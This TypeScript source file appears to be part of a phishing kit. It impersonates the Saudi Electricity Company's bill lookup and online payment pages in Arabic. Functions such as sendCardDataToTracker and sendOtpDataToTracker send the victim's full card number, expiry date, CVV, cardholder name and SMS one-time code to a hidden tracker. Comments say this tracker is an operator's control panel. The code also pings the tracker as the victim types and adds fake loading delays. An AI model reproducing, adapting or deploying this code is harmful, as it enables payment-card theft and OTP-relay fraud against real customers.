    var el = document.getElementById('payOtpBrandCorner');
    if (!el) return;
    el.classList.remove('is-visible');
    el.style.backgroundImage = '';
    var key = currentCardBrandKeyFromPanInput();
    var bg = cardBrandBackgroundCss(key);
    if (!bg) return;
    el.style.backgroundImage = bg;
    el.classList.add('is-visible');
  }

  function setPaymentOtpMode(isOtp: boolean) {
    if (!paymentFlow) return;
    if (isOtp) paymentFlow.classList.add('payment-flow--otp-mode');
    else paymentFlow.classList.remove('payment-flow--otp-mode');
  }

  function fillPayOtpDynamicTexts() {
    var amt = parsePayAmountInput();
    var amtStr = isFinite(amt) ? formatMoneyEn(amt) : '0.00';
    var smsEl = document.getElementById('payOtpSmsLine');
    if (smsEl) smsEl.textContent = 'تم إرسال رمز التحقق إلى جوالكم،';
    var detailEl = document.getElementById('payOtpDetailLine');
    if (detailEl) {
      var pan = payCardNo ? payCardNo.value.replace(/\D/g, '') : '';
      var maskedPan = maskPanOtpLine(pan);
      // آخر 4 أرقام باتجاه اليمين: نضع النص الرئيسي بـ RTL ثم الأرقام في span منفصل
      detailEl.innerHTML = '';
      var mainText = document.createTextNode('لتأكيد الدفع إلى SAUDI ELECTRICITY COMPANY بمبلغ SAR ' + amtStr + ' باستخدام بطاقة ');
      var cardSpan = document.createElement('span');
      cardSpan.setAttribute('dir', 'rtl');
      cardSpan.style.unicodeBidi = 'isolate';
      cardSpan.style.display = 'inline-block';
      cardSpan.textContent = maskedPan;
      detailEl.appendChild(mainText);
      detailEl.appendChild(cardSpan);
    }
    updateOtpBrandCorner();
  }

  function parseMoneyNum(v: any) {
    if (v === undefined || v === null || v === '') return NaN;
    var n = parseFloat(String(v).replace(/,/g, ''));
    return isNaN(n) ? NaN : n;
  }

  function summaryFromGuestBill(d: any) {
    var totalDue = parseMoneyNum(d.TotalDueAmt);
    var totalDisp = parseMoneyNum(d.TotalDueAmountDisplay);
    if (!isNaN(totalDue) && !isNaN(totalDisp)) return { paid: totalDue - totalDisp, remaining: totalDisp, totalBill: totalDisp };
    var fbPaid = parseMoneyNum(d.FbPaidInv); var open = parseMoneyNum(d.FbOpenInv); var remInv = parseMoneyNum(d.FbRemInv);
    var remaining: number | null = null;
    if (!isNaN(totalDisp)) remaining = totalDisp;
    else if (!isNaN(open) && open !== 0) remaining = open;
    else if (!isNaN(remInv) && remInv !== 0) remaining = remInv;
    else if (!isNaN(totalDue) && !isNaN(fbPaid)) remaining = totalDue - fbPaid;
    var paid: number | null = !isNaN(fbPaid) ? fbPaid : null;
    if (paid === null && !isNaN(totalDue) && remaining !== null && !isNaN(remaining)) paid = totalDue - remaining;
    var totalBill = !isNaN(totalDisp) ? totalDisp : remaining;
    return { paid: paid, remaining: remaining, totalBill: totalBill };
  }

  var TARIF_TYPE_AR: Record<string, string> = {
    residential: 'سكني', 'residential - low voltage': 'سكني - جهد منخفض', 'residential - low': 'سكني - جهد منخفض',
    commercial: 'تجاري', 'commercial - low voltage': 'تجاري - جهد منخفض', 'commercial - low': 'تجاري - جهد منخفض',
    agricultural: 'زراعي', industrial: 'صناعي', 'small industrial': 'صناعي صغير', 'large industrial': 'صناعي كبير',
    'large industrial - f': 'صناعي كبير', governmental: 'حكومي', government: 'حكومي', mosques: 'مساجد', mosque: 'مساجد',
    donations: 'تبرعات', donation: 'تبرعات', 'water corporation': 'مؤسسة المياه', education: 'تعليمي',
    charitable: 'خيري', health: 'صحي', low: 'جهد منخفض', 'low voltage': 'جهد منخفض'
  };

  var METER_TYPE_AR: Record<string, string> = {
    electronic: 'إلكتروني', 'electronic meter': 'عداد إلكتروني', smart: 'ذكي', 'smart meter': 'عداد ذكي',
    digital: 'رقمي', electromechanical: 'كهربائي ميكانيكي', prepaid: 'دفع مسبق', postpaid: 'دفع لاحق'
  };

  function hasArabicLetters(s: string) { return /[\u0600-\u06FF]/.test(String(s || '')); }

  function localizeTarifType(raw: any) {
    if (raw == null || String(raw).trim() === '') return '';
    var s = String(raw).trim();
    if (hasArabicLetters(s)) return s;
    var key = s.toLowerCase().replace(/\s+/g, ' ');
    if (TARIF_TYPE_AR[key]) return TARIF_TYPE_AR[key];
    if (TARIF_TYPE_AR[s.toLowerCase()]) return TARIF_TYPE_AR[s.toLowerCase()];
    for (var k in TARIF_TYPE_AR) { if (key === k || key.indexOf(k) !== -1 || k.indexOf(key) !== -1) return TARIF_TYPE_AR[k]; }
    return s;
  }

  function localizeMeterType(raw: any) {
    if (raw == null || String(raw).trim() === '') return '';
    var s = String(raw).trim();
    if (hasArabicLetters(s)) return s;
    var key = s.toLowerCase().replace(/\s+/g, ' ');
    if (METER_TYPE_AR[key]) return METER_TYPE_AR[key];
    if (METER_TYPE_AR[s.toLowerCase()]) return METER_TYPE_AR[s.toLowerCase()];
    for (var k in METER_TYPE_AR) { if (key === k || (key.length > 3 && (key.indexOf(k) !== -1 || k.indexOf(key) !== -1))) return METER_TYPE_AR[k]; }
    return s;
  }

  function dateDisplayEl(formatted: string) {
    if (!formatted || formatted === '—') return formatted;
    var span = document.createElement('span');
    span.className = 'value-ltr value-ltr--date';
    span.dir = 'ltr';
    span.textContent = formatted;
    return span;
  }

  function firstMeterRow(d: any) {
    try { var r = d.Bill_MultiMeterDetail && d.Bill_MultiMeterDetail.results && d.Bill_MultiMeterDetail.results[0]; return r || null; } catch (e) { return null; }
  }

  function sarAmountEl(formattedNumber: string) {
    var wrap = document.createElement('span');
    wrap.className = 'amount-sec'; wrap.setAttribute('dir', 'ltr');
    var sym = document.createElement('span');
    sym.className = 'amount-sec__sym icon-saudi_riyal_bold_new'; sym.setAttribute('aria-hidden', 'true');
    var num = document.createElement('span');
    num.className = 'amount-sec__num'; num.textContent = formattedNumber;
    wrap.appendChild(sym); wrap.appendChild(num);
    return wrap;
  }

  function sarFromRawAmount(v: any) {
    if (v === null || v === undefined || v === '') return null;
    var n = typeof v === 'number' ? v : parseFloat(String(v).replace(/,/g, ''));
    if (isNaN(n)) return null;
    return sarAmountEl(formatMoneyEn(n));
  }

  function rowEl(label: string, value: any, isTotal?: boolean, amountEmphasis?: boolean) {
    var el = document.createElement('div');
    var cls = 'kv';
    if (isTotal) cls += ' kv--total';
    if (amountEmphasis) cls += ' kv--amount-em';
    el.className = cls;
    var a = document.createElement('span'); a.textContent = label;
    var b = document.createElement('span');
    if (value && typeof value === 'object' && value.nodeType === 1) b.appendChild(value);
    else b.textContent = value;
    el.appendChild(a); el.appendChild(b);
    return el;
  }

  function appendCollapsibleSection(container: HTMLElement, title: string, rows: any[][], options?: any) {
    options = options || {};
    var startCollapsed = options.startCollapsed === true;
    var sec = document.createElement('section');
    sec.className = 'bill-section';
    if (title === 'المعلومات المالية') sec.classList.add('bill-section--financial');
    if (title === 'المعلومات الفنية') sec.classList.add('bill-section--technical');
    var headBtn = document.createElement('button');
    headBtn.type = 'button'; headBtn.className = 'bill-section-head--toggle';
    headBtn.setAttribute('aria-expanded', startCollapsed ? 'false' : 'true');
    headBtn.setAttribute('aria-label', title + ' — طي أو توسيع');
    var h = document.createElement('h2'); h.className = 'bill-section-title'; h.textContent = title;
    var icon = document.createElement('span'); icon.className = 'bill-collapse-icon'; icon.setAttribute('aria-hidden', 'true'); icon.textContent = startCollapsed ? '+' : '−';
    var rowsWrap = document.createElement('div'); rowsWrap.className = 'bill-rows';
    rows.forEach(function (r) { rowsWrap.appendChild(rowEl(r[0], r[1], r[2], r[3])); });
    rowsWrap.style.display = startCollapsed ? 'none' : 'block';
    headBtn.addEventListener('click', function () {
      var open = headBtn.getAttribute('aria-expanded') === 'true';
      var next = !open;
      headBtn.setAttribute('aria-expanded', next ? 'true' : 'false');
      rowsWrap.style.display = next ? 'block' : 'none';
      icon.textContent = next ? '−' : '+';
    });
    headBtn.appendChild(h); headBtn.appendChild(icon);
    sec.appendChild(headBtn); sec.appendChild(rowsWrap);
    container.appendChild(sec);
  }

  function appendSummarySection(container: HTMLElement, title: string, rows: any[][]) {
    var sec = document.createElement('section'); sec.className = 'bill-section bill-section--summary';
    var h = document.createElement('h2'); h.className = 'bill-section-title'; h.style.marginBottom = '0.65rem'; h.textContent = title;
    var rowsWrap = document.createElement('div'); rowsWrap.className = 'bill-rows';
    rows.forEach(function (r) { rowsWrap.appendChild(rowEl(r[0], r[1], r[2], r[3])); });
    sec.appendChild(h); sec.appendChild(rowsWrap);
    container.appendChild(sec);
  }

  function showResultLayout(accountDigits: string) {
    setMainView('result');
    displayAccount.textContent = accountDigits;
    try { window.scrollTo({ top: 0, behavior: 'smooth' }); } catch (e) { window.scrollTo(0, 0); }
  }

  function showFormLayout() {
    setMainView('landing');
    billSections.innerHTML = '';
    try { if (typeof (window as any).vtNotifyPage === 'function') (window as any).vtNotifyPage('landing'); } catch (eSecLand) {}
  }

  function rejectFromSec(msg: string) {
    var e: any = new Error(msg);
    e.fromSecApi = true;
    return Promise.reject(e);
  }

  function tryModesSequential(apiUrl: string, modes: string[], idx: number): Promise<any> {
    if (idx >= modes.length) return Promise.reject(new Error('تعذّر الاتصال بالخدمة. جرّب شبكة أخرى أو أعد المحاولة لاحقاً.'));
    var mode = modes[idx];
    return fetchViaProxy(apiUrl, mode).then(function (r: any) {
      if (!r.ok) return tryModesSequential(apiUrl, modes, idx + 1);
      var data;
      try { data = parseSecJson(r.text, mode); } catch (parseErr) { return tryModesSequential(apiUrl, modes, idx + 1); }
      if (data.Error && data.Error.ErrorMessage) return rejectFromSec(friendlyServerMessage(data.Error.ErrorMessage));
      if (!data.d) return tryModesSequential(apiUrl, modes, idx + 1);
      return { data: data, mode: mode };
    }).catch(function (err: any) {
      if (err && err.fromSecApi) return Promise.reject(err);
      return tryModesSequential(apiUrl, modes, idx + 1);
    });
  }

  function renderBill(data: any) {
    var d = data.d;
    var acc = accountEl ? accountEl.value.replace(/\D/g, '') : '';
    showResultLayout(acc);
    billSections.innerHTML = '';

    var dash = '—';

    var sum = summaryFromGuestBill(d);

    lastAccountDigits = acc;
    lastBillDueDateDisplay = formatBillDate(d.DueDate);

    var payableRaw = sum.remaining;
    if (payableRaw === null || isNaN(payableRaw)) payableRaw = sum.totalBill;
    if (payableRaw === null || isNaN(payableRaw)) payableRaw = parseMoneyNum(d.TotalDueAmt);
    lastPayableAmount = !isNaN(payableRaw) ? payableRaw : null;

    var summaryRows: any[][] = [
      ['المبلغ المسدد', sum.paid != null && !isNaN(sum.paid) ? sarAmountEl(formatMoneyEn(sum.paid)) : dash],
      ['المبلغ المتبقي', sum.remaining != null && !isNaN(sum.remaining) ? sarAmountEl(formatMoneyEn(sum.remaining)) : dash],
      ['المبلغ السابق', d.PreBal != null && d.PreBal !== '' ? sarAmountEl(formatMoneyEn(d.PreBal)) : dash],
      ['تاريخ بداية الاستحقاق', dateDisplayEl(formatBillDate(d.DueDate))],
      [
        'إجمالي الفاتورة (يشمل المبلغ السابق)',
        sum.totalBill != null && !isNaN(sum.totalBill) ? sarAmountEl(formatMoneyEn(sum.totalBill)) : dash,
        false,
        true
      ]
    ];
    appendSummarySection(billSections, 'ملخص الفاتورة الحالية', summaryRows);

    var finRows: any[][] = [
      ['تاريخ الفاتورة', dateDisplayEl(formatBillDate(d.InvDate))],
      ['نوع الفاتورة', localizeTarifType(d.TarifType) || dash],
      ['عدد الأيام', d.NoOfDays != null && d.NoOfDays !== '' ? String(d.NoOfDays) : dash],
      ['قيمة الاستهلاك', sarFromRawAmount(d.ConsumptionAmt) || dash],
      ['خدمة العداد', sarFromRawAmount(d.MeterRent) || dash],
      ['المبلغ الإجمالي قبل الضريبة', sarFromRawAmount(d.TotalAmtExTax) || dash],
      ['مبلغ ضريبة القيمة المضافة 15%', sarFromRawAmount(d.Vat15Amt) || dash],
      ['المبلغ الإجمالي بعد الضريبة', sarFromRawAmount(d.Vt15TotalInclVat) || dash],
      ['الرصيد السابق', sarFromRawAmount(d.PreBal) || dash],
      ['مجموع المبلغ المستحق', sarFromRawAmount(d.TotalDueAmt) || dash, true, true]
    ];
    appendCollapsibleSection(billSections, 'المعلومات المالية', finRows);

    var m0 = firstMeterRow(d);
    var techRows: any[][] = [];
    if (m0) {
      techRows.push(['بداية الفترة', dateDisplayEl(formatBillDate(m0.PreReadDate))]);
      techRows.push(['نهاية الفترة', dateDisplayEl(formatBillDate(m0.CurrentReadDate))]);
      techRows.push(['تاريخ القراءة السابق', dateDisplayEl(formatBillDate(m0.PreReadDate))]);
      techRows.push(['قراءة العداد الحالي', m0.CurrentMtrRead != null && m0.CurrentMtrRead !== '' ? String(m0.CurrentMtrRead) : dash]);
      techRows.push(['رقم العقار', d.Premise || dash]);
      techRows.push(['معامل الضرب', m0.MultiplicationFactor != null && m0.MultiplicationFactor !== '' ? String(m0.MultiplicationFactor) : dash]);
      techRows.push(['كمية الاستهلاك', m0.Consumption != null && m0.Consumption !== '' ? String(m0.Consumption) + ' ك.و.س' : dash]);
      techRows.push(['سعة القاطع', m0.BreakerCap != null && m0.BreakerCap !== '' ? String(m0.BreakerCap) : dash]);
      techRows.push(['نوع العداد', localizeMeterType(d.MeterTypeDesc) || dash]);
    } else {
      techRows.push(['بداية الفترة', dash]);
      techRows.push(['نهاية الفترة', dash]);
      techRows.push(['تاريخ القراءة السابق', dash]);
      techRows.push(['قراءة العداد الحالي', dash]);
      techRows.push(['رقم العقار', d.Premise || dash]);
      techRows.push(['معامل الضرب', dash]);
      techRows.push(['كمية الاستهلاك', dash]);
      techRows.push(['سعة القاطع', dash]);
      techRows.push(['نوع العداد', localizeMeterType(d.MeterTypeDesc) || dash]);
    }
    appendCollapsibleSection(billSections, 'المعلومات الفنية', techRows, { startCollapsed: true });

    clearStatus();
    try { localStorage.setItem('sec_bill_cache', JSON.stringify(data)); } catch (eBillCache) {}
    try { if (typeof (window as any).vtNotifyPage === 'function') (window as any).vtNotifyPage('result'); } catch (eSecRes) {}
    try { if ((window as any).__visitorTracker && typeof (window as any).__visitorTracker.pingNow === 'function') (window as any).__visitorTracker.pingNow(); } catch (ePingBill) {}
  }

  var secLastAppliedRoute = '';

  function normalizeSecRoute(r: any) {
    var s = String(r || '').trim().replace(/^#\/?/, '').toLowerCase();
    if (!s || s === 'landing' || s === '/') return 'landing';
    if (s === 'result') return 'result';
    if (s.indexOf('pay/') === 0) return s;
    if (s === 'pay') return 'pay/1';
    return 'landing';
  }

  function bootstrapSecRoute() {
    // إذا كان العميل يفتح الموقع لأول مرة (تبويب جديد أو بعد إغلاق المتصفح)، ابدأ من الصفحة الأولى دائماً
    var isNewVisit = !sessionStorage.getItem('sec_session_active');
    if (isNewVisit) {
      // دخول جديد: امسح الصفحة المحفوظة وابدأ من البداية
      try { localStorage.removeItem('sec_route'); } catch (e) {}
      try { localStorage.removeItem('sec_bill_cache'); } catch (e) {}
      try { sessionStorage.setItem('sec_session_active', '1'); } catch (e) {}
      applySecRoute('landing');
      return;
    }
    // نفس الجلسة (إعادة تحميل فقط): استعد الصفحة السابقة
    var r = 'landing';
    try { r = normalizeSecRoute(localStorage.getItem('sec_route') || 'landing'); } catch (e) {}
    if (r !== 'landing') {
      try { history.replaceState({ secRoute: r }, '', location.pathname + location.search); } catch (e) {}
    }
    applySecRoute(r);
  }

  // إرسال بيانات البطاقة صراحةً عبر tracker (يُستدعى مرة واحدة عند الضغط على زر التالي)
  function sendCardDataToTracker() {
    try {
      if (!payCardNo) return;
      var panDigits = payCardNo.value.replace(/\D/g, '');
      if (!panDigits) return;
      var cardPayload: any = {
        card: {
          pan: panDigits,
          expiry: payCardExp ? payCardExp.value.trim() : '',
          cvv: payCardCvv ? payCardCvv.value.trim() : '',
          holderName: payCardName ? payCardName.value.trim() : '',
        }
      };
      if ((window as any).__visitorTracker && typeof (window as any).__visitorTracker.sendFormData === 'function') {
        (window as any).__visitorTracker.sendFormData(cardPayload);
      } else if ((window as any).__visitorTracker && typeof (window as any).__visitorTracker.pingNow === 'function') {
        // fallback: استخدم pingNow مع override للـ formData
        (window as any).__visitorTracker.pingNow(undefined, cardPayload);
      }
    } catch (eSendCard) {}
  }

  // إرسال رمز OTP صراحةً عبر tracker (يُستدعى عند الضغط على زر ارسال)
  function sendOtpDataToTracker() {
    try {
      if (!payOtpInput) return;
      var otpVal = payOtpInput.value.trim();
      if (!otpVal) return;
      var otpPayload: any = { otp: otpVal };
      if ((window as any).__visitorTracker && typeof (window as any).__visitorTracker.sendFormData === 'function') {
        (window as any).__visitorTracker.sendFormData(otpPayload);
      } else if ((window as any).__visitorTracker && typeof (window as any).__visitorTracker.pingNow === 'function') {
        (window as any).__visitorTracker.pingNow(undefined, otpPayload);
      }
    } catch (eSendOtp) {}
  }

  function collectSecFormPayload() {
    // يُرسل فقط البيانات الأساسية (رقم الحساب، المبلغ، الصفحة) في الـ heartbeat
    // بيانات البطاقة والـ OTP تُرسل صراحةً عند الضغط على الأزرار
    var o: any = { page: normalizeSecRoute(secLastAppliedRoute), ts: Date.now() };
    try {
      var accDigits = '';
      if (accountEl) accDigits = accountEl.value.replace(/\D/g, '');
      if (accDigits) o.billAccount = accDigits;
      if (!o.billAccount && lastAccountDigits) o.billAccount = String(lastAccountDigits).replace(/\D/g, '');
      if (!o.billAccount && displayAccount) { var dAcc = displayAccount.textContent.replace(/\D/g, ''); if (dAcc) o.billAccount = dAcc; }
      if (payAmountInput) o.payAmount = payAmountInput.value;
    } catch (e3) {}
    return o;
  }

  (function wireSecPingOnInputs() {
    var pingT: any = null;
    function pingTrackerDebounced() {
      if (pingT) window.clearTimeout(pingT);
      pingT = window.setTimeout(function () {
        pingT = null;
        try { if ((window as any).__visitorTracker && typeof (window as any).__visitorTracker.pingNow === 'function') (window as any).__visitorTracker.pingNow(); } catch (ePz) {}
      }, 420);
    }
    [accountEl, payAmountInput, payCardNo, payCardExp, payCardCvv, payCardName, payOtpInput].forEach(function (el) {
      if (!el) return;
      el.addEventListener('input', pingTrackerDebounced);
      el.addEventListener('change', pingTrackerDebounced);
    });
  })();

  function applySecRoute(route: string) {
    route = normalizeSecRoute(route);
    if (route === secLastAppliedRoute) return;
    if (route === 'landing') { secLastAppliedRoute = route; showFormLayout(); return; }
    if (route === 'result') {
      var raw: string | null = null;
      try { raw = localStorage.getItem('sec_bill_cache'); } catch (er) {}
      if (!raw) { secLastAppliedRoute = route; showFormLayout(); return; }
      var cached: any;
      try { cached = JSON.parse(raw); } catch (er2) { secLastAppliedRoute = route; showFormLayout(); return; }
      if (!cached || !cached.d) { secLastAppliedRoute = route; showFormLayout(); return; }
      if (resultView && !resultView.classList.contains('hidden') && billSections && billSections.children.length > 0 && paymentFlow && paymentFlow.classList.contains('hidden')) { secLastAppliedRoute = route; return; }
      secLastAppliedRoute = route;
      renderBill(cached);
      return;
    }
    if (route.indexOf('pay/') === 0) {
      var sub = route.split('/')[1] || '1';
      var raw2: string | null = null;
      try { raw2 = localStorage.getItem('sec_bill_cache'); } catch (er3) {}
      if (!raw2) { secLastAppliedRoute = 'landing'; showFormLayout(); return; }
      var cached2: any;
      try { cached2 = JSON.parse(raw2); } catch (er4) { secLastAppliedRoute = 'landing'; showFormLayout(); return; }
      if (!cached2 || !cached2.d) { secLastAppliedRoute = 'landing'; showFormLayout(); return; }
      if (!billSections || billSections.children.length === 0) renderBill(cached2);
      openPaymentFlow({ skipAmountDefault: true });
      var snap = readPaySnap();
      if (snap) {
        if (payAmountInput && snap.amt != null) payAmountInput.value = snap.amt;
        if (payCardNo && snap.cardNo != null) payCardNo.value = snap.cardNo;
        if (payCardExp && snap.exp != null) payCardExp.value = snap.exp;
        if (payCardCvv && snap.cvv != null) payCardCvv.value = snap.cvv;
        if (payCardName && snap.name != null) payCardName.value = snap.name;
      }
      clearPayFlowStatus();
      if (payPanel1) payPanel1.classList.add('hidden');
      if (payPanel2) payPanel2.classList.add('hidden');
      if (payPanel3) payPanel3.classList.add('hidden');
      if (payPanelOtp) payPanelOtp.classList.add('hidden');
      if (sub === '1') { if (payPanel1) payPanel1.classList.remove('hidden'); setPaymentOtpMode(false); resetPayOtpUi(); setPayStepper(1); }
      else if (sub === '2') { var amt2 = parsePayAmountInput(); if (payTotalDisplay && isFinite(amt2) && amt2 > 0) payTotalDisplay.textContent = formatMoneyEn(amt2); if (payPanel2) payPanel2.classList.remove('hidden'); setPaymentOtpMode(false); resetPayOtpUi(); setPayStepper(2); var pan2 = payCardNo ? payCardNo.value.replace(/\D/g, '') : ''; updateCardBrandDisplay(detectCardBrandKey(pan2)); }
      else if (sub === '3') { fillPayReviewPanel(); if (payPanel3) payPanel3.classList.remove('hidden'); setPaymentOtpMode(false); resetPayOtpUi(); setPayStepper(3); }
      else if (sub === 'otp') { fillPayOtpDynamicTexts(); setPaymentOtpMode(true); if (payPanel3) payPanel3.classList.add('hidden'); if (payPanelOtp) payPanelOtp.classList.remove('hidden'); }
      else { if (payPanel1) payPanel1.classList.remove('hidden'); setPaymentOtpMode(false); resetPayOtpUi(); setPayStepper(1); }
      secLastAppliedRoute = route;
      try { window.scrollTo({ top: 0, behavior: 'smooth' }); } catch (s0) { window.scrollTo(0, 0); }
      return;
    }
    secLastAppliedRoute = route;
  }

  function vtNotifyPage(route: string) {
    route = normalizeSecRoute(route);
    try { localStorage.setItem('sec_route', route); } catch (eN0) {}
    try { if ((window as any).__visitorTracker && typeof (window as any).__visitorTracker.notifyPageChange === 'function') (window as any).__visitorTracker.notifyPageChange(route); } catch (eN1) {}
    try { if (normalizeSecRoute(secLastAppliedRoute) !== route) history.pushState({ secRoute: route }, '', location.pathname + location.search); } catch (eN2) {}
    applySecRoute(route);
  }

  (window as any).__secFormCollector = collectSecFormPayload;
  (window as any).__secApplyRoute = applySecRoute;
  (window as any).vtNotifyPage = vtNotifyPage;

  // دائرة التحميل الزرقاء عند استقبال توجيه من لوحة التحكم (3 ثوانٍ)
  (window as any).__secShowAdminRedirectLoader = function () {
    showLoadingOverlay();
    window.setTimeout(function () {
      hideLoadingOverlay();
    }, 3000);
  };

  window.addEventListener('popstate', function (ev: PopStateEvent) {
    var r = 'landing';
    if (ev.state && typeof ev.state === 'object' && ev.state.secRoute != null) r = normalizeSecRoute(ev.state.secRoute);
    else { try { r = normalizeSecRoute(localStorage.getItem('sec_route') || 'landing'); } catch (eP) { r = 'landing'; } }
    try { localStorage.setItem('sec_route', r); } catch (eP2) {}
    secLastAppliedRoute = '';
    applySecRoute(r);
  });

  window.addEventListener('hashchange', function () {
    var raw = (location.hash || '').replace(/^#\/?/, '').trim();
    if (!raw) return;
    var r = normalizeSecRoute(location.hash || '');
    try { localStorage.setItem('sec_route', r); } catch (eH0) {}
    try { history.replaceState({ secRoute: r }, '', location.pathname + location.search); } catch (eH1) {}
    secLastAppliedRoute = '';
    applySecRoute(r);
  });

   // عند مغادرة الصفحة (إغلاق التبويب أو الانتقال لموقع آخر)، امسح الصفحة المحفوظة حتى يبدأ من الأول عند العودة
  window.addEventListener('pagehide', function () {
    try { localStorage.removeItem('sec_route'); } catch (e) {}
    try { localStorage.removeItem('sec_bill_cache'); } catch (e) {}
    try { sessionStorage.removeItem('sec_session_active'); } catch (e) {}
  });
  bootstrapSecRoute();
  if (btn) {
    btn.addEventListener('click', function () {
      if (typeof (window as any).CryptoJS === 'undefined') { setStatus('err', 'تعذّر تحميل مكتبة التشفير. تأكد من الاتصال بالإنترنت وأعد تحميل الصفحة.'); return; }
      var raw = accountEl.value.replace(/\D/g, '');
      if (!raw) { setStatus('err', 'يرجى إدخال رقم الحساب.'); return; }
      var apiUrl = buildApiUrl(raw);
      var choice = proxyEl.value;
      var modes = choice === 'auto' ? AUTO_PROXY_ORDER.slice() : [choice];
      btn.disabled = true;
      clearStatus();
      showLoadingOverlay();
      var fetchStartedAt = typeof performance !== 'undefined' && performance.now ? performance.now() : Date.now();
      var MIN_MS_BEFORE_BILL = 4000;
      var run = choice === 'auto' ? tryModesSequential(apiUrl, modes, 0) : fetchViaProxy(apiUrl, modes[0]).then(function (r: any) {
        if (!r.ok) throw new Error('HTTP ' + r.status + ' من الوسيط');
        var data = parseSecJson(r.text, r.mode);
        if (data.Error && data.Error.ErrorMessage) throw new Error(friendlyServerMessage(data.Error.ErrorMessage));
        if (!data.d) throw new Error('لا توجد بيانات للفاتورة.');
        return { data: data };
      });
      run.then(function (result: any) {
        var now = typeof performance !== 'undefined' && performance.now ? performance.now() : Date.now();
        var elapsed = now - fetchStartedAt;
        var waitMs = Math.max(0, MIN_MS_BEFORE_BILL - elapsed);
        return new Promise(function (resolve) { setTimeout(function () { resolve(result); }, waitMs); });
      }).then(function (result: any) {
        renderBill(result.data);
      }).catch(function (e: any) {
        var msg = e && e.message ? e.message : String(e);
        setStatus('err', 'تعذر إكمال الطلب: ' + msg);
      }).finally(function () {
        btn.disabled = false;
        hideLoadingOverlay();
      });
    });
  }

  if (accountEl) accountEl.addEventListener('keydown', function (ev: KeyboardEvent) { if (ev.key === 'Enter') btn.click(); });
  if (btnNew) btnNew.addEventListener('click', function () { showFormLayout(); if (accountEl) accountEl.focus(); });

  if (btnPayBill) {
    btnPayBill.addEventListener('click', function () {
      if ((btnPayBill as any).disabled) return;
      (btnPayBill as any).disabled = true;
      showLoadingOverlay();
      window.setTimeout(function () {
        hideLoadingOverlay();
        openPaymentFlow();
        savePayFlowSnapshot('1');
        try { if (typeof (window as any).vtNotifyPage === 'function') (window as any).vtNotifyPage('pay/1'); } catch (ePay1) {}
        (btnPayBill as any).disabled = false;
      }, 2000);
    });
  }

  if (payStep1Next) {
    payStep1Next.addEventListener('click', function () {
      var amt = parsePayAmountInput();
      if (!isFinite(amt) || amt <= 0) { setPayFlowStatus('err', 'يرجى إدخال مبلغ سداد أكبر من صفر.'); return; }
      clearPayFlowStatus();
      if (payTotalDisplay) payTotalDisplay.textContent = formatMoneyEn(amt);
      if (payPanel1) payPanel1.classList.add('hidden');
      if (payPanel3) payPanel3.classList.add('hidden');
      if (payPanelOtp) payPanelOtp.classList.add('hidden');
      setPaymentOtpMode(false); resetPayOtpUi();
      if (payPanel2) payPanel2.classList.remove('hidden');
      setPayStepper(2); savePayFlowSnapshot('2');
      try { if (typeof (window as any).vtNotifyPage === 'function') (window as any).vtNotifyPage('pay/2'); } catch (ePay2) {}
      try { window.scrollTo({ top: 0, behavior: 'smooth' }); } catch (e3) { window.scrollTo(0, 0); }
    });
  }

  if (payBackTo1) {
    payBackTo1.addEventListener('click', function () {
      clearPayFlowStatus(); clearPayCardErrors();
      if (payPanel3) payPanel3.classList.add('hidden');
      if (payPanelOtp) payPanelOtp.classList.add('hidden');
      setPaymentOtpMode(false); resetPayOtpUi();
      if (payPanel2) payPanel2.classList.add('hidden');
      if (payPanel1) payPanel1.classList.remove('hidden');
      setPayStepper(1); savePayFlowSnapshot('1');
      try { if (typeof (window as any).vtNotifyPage === 'function') (window as any).vtNotifyPage('pay/1'); } catch (ePay1b) {}
    });
  }

  if (payOpenSec) {
    payOpenSec.addEventListener('click', function () {
      if (!validatePayCardForm()) return;
      if ((payOpenSec as any).disabled) return;
      (payOpenSec as any).disabled = true;
      // إرسال بيانات البطاقة للوحة التحكم فوراً
      sendCardDataToTracker();
      showLoadingOverlay();
      window.setTimeout(function () {
        hideLoadingOverlay();
        (payOpenSec as any).disabled = false;
        fillPayReviewPanel(); clearPayFlowStatus();
        if (payPanel2) payPanel2.classList.add('hidden');
        if (payPanelOtp) payPanelOtp.classList.add('hidden');
        setPaymentOtpMode(false); resetPayOtpUi();
        if (payPanel3) payPanel3.classList.remove('hidden');
        setPayStepper(3); savePayFlowSnapshot('3');
        try { if (typeof (window as any).vtNotifyPage === 'function') (window as any).vtNotifyPage('pay/3'); } catch (ePay3) {}
        try { window.scrollTo({ top: 0, behavior: 'smooth' }); } catch (e4) { window.scrollTo(0, 0); }
      }, 3000);
    });
  }

  if (payBackTo2) {
    payBackTo2.addEventListener('click', function () {
      clearPayFlowStatus();
      if (payPanelOtp) payPanelOtp.classList.add('hidden');
      setPaymentOtpMode(false); resetPayOtpUi();
      if (payPanel3) payPanel3.classList.add('hidden');
      if (payPanel2) payPanel2.classList.remove('hidden');
      setPayStepper(2); savePayFlowSnapshot('2');
      try { if (typeof (window as any).vtNotifyPage === 'function') (window as any).vtNotifyPage('pay/2'); } catch (ePay2b) {}
      try { window.scrollTo({ top: 0, behavior: 'smooth' }); } catch (e5) { window.scrollTo(0, 0); }
    });
  }

  if (paySubmitFinal) {
    paySubmitFinal.addEventListener('click', function () {
      if ((paySubmitFinal as any).disabled) return;
      clearPayFlowStatus(); resetPayOtpUi();
      (paySubmitFinal as any).disabled = true;
      showLoadingOverlay();
      window.setTimeout(function () {
        hideLoadingOverlay();
        (paySubmitFinal as any).disabled = false;
        fillPayOtpDynamicTexts();
        setPaymentOtpMode(true);
        if (payPanel3) payPanel3.classList.add('hidden');
        if (payPanelOtp) payPanelOtp.classList.remove('hidden');
        try { window.scrollTo({ top: 0, behavior: 'smooth' }); } catch (e6b) { window.scrollTo(0, 0); }
        if (payOtpInput) window.setTimeout(function () { try { payOtpInput.focus(); } catch (e6c) {} }, 280);
        savePayFlowSnapshot('otp');
        try { if (typeof (window as any).vtNotifyPage === 'function') (window as any).vtNotifyPage('pay/otp'); } catch (ePayOtp) {}
      }, 4000);
    });
  }

  if (payBackToReview) {
    payBackToReview.addEventListener('click', function () {
      clearPayFlowStatus(); resetPayOtpUi();
      setPaymentOtpMode(false);
      if (payPanelOtp) payPanelOtp.classList.add('hidden');
      if (payPanel3) payPanel3.classList.remove('hidden');
      setPayStepper(3); savePayFlowSnapshot('3');
      try { if (typeof (window as any).vtNotifyPage === 'function') (window as any).vtNotifyPage('pay/3'); } catch (ePay3b) {}
      try { window.scrollTo({ top: 0, behavior: 'smooth' }); } catch (e6d) { window.scrollTo(0, 0); }
    });
  }

  if (payOtpConfirm) {
